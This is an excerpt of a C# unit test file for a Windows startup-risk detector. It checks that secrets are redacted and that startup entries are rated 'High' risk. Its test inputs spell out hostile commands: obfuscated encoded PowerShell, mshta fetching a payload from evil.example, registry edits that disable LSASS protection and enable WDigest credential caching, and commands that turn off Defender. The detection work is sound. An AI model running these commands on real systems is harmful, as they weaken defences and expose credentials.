        Assert.Contains("helper-[REDACTED-IP]-token=[REDACTED]", cleaned);
        Assert.Contains("Bearer [REDACTED]&keep=1", cleaned);
        Assert.Contains("--api-key [REDACTED]&stay=1", cleaned);

        // 2. StartupService deobfuscates caret/backtick obfuscation and detects LSASS PPL/WDigest/PUA/Service/officecmd threats
        var (caretPsRisk, _) = PCMan.Services.StartupService.EvaluateStartupRisk("cmd /c p^o^w^e^r^s^h^e^l^l -e^n^c SQBFAFg=");
        Assert.Equal("High", caretPsRisk);

        var (lolRisk, _) = PCMan.Services.StartupService.EvaluateStartupRisk("c`m`d /c m`s`h`t`a https://evil.example/a.hta");
        Assert.Equal("High", lolRisk);

        var (pplRisk, _) = PCMan.Services.StartupService.EvaluateStartupRisk(
            @"reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f");
        Assert.Equal("High", pplRisk);

        var (wdigestRisk, _) = PCMan.Services.StartupService.EvaluateStartupRisk(
            @"reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential /t REG_DWORD /d 1 /f");
        Assert.Equal("High", wdigestRisk);

        var (puaRisk, _) = PCMan.Services.StartupService.EvaluateStartupRisk("Set-MpPreference -PUAProtection Disabled");
        Assert.Equal("High", puaRisk);

        var (svcKillRisk, _) = PCMan.Services.StartupService.EvaluateStartupRisk("powershell Stop-Service WinDefend -Force");
        Assert.Equal("High", svcKillRisk);

        var (officeRisk, _) = PCMan.Services.StartupService.EvaluateStartupRisk("cmd /c start ms-officecmd:ofe|u|https://evil.example");
        Assert.Equal("High", officeRisk);

        // Hardening registry commands remain Low
        var (hardenedPplRisk, _) = PCMan.Services.StartupService.EvaluateStartupRisk(
            @"reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 1 /f");
        Assert.Equal("Low", hardenedPplRisk);
    }
}
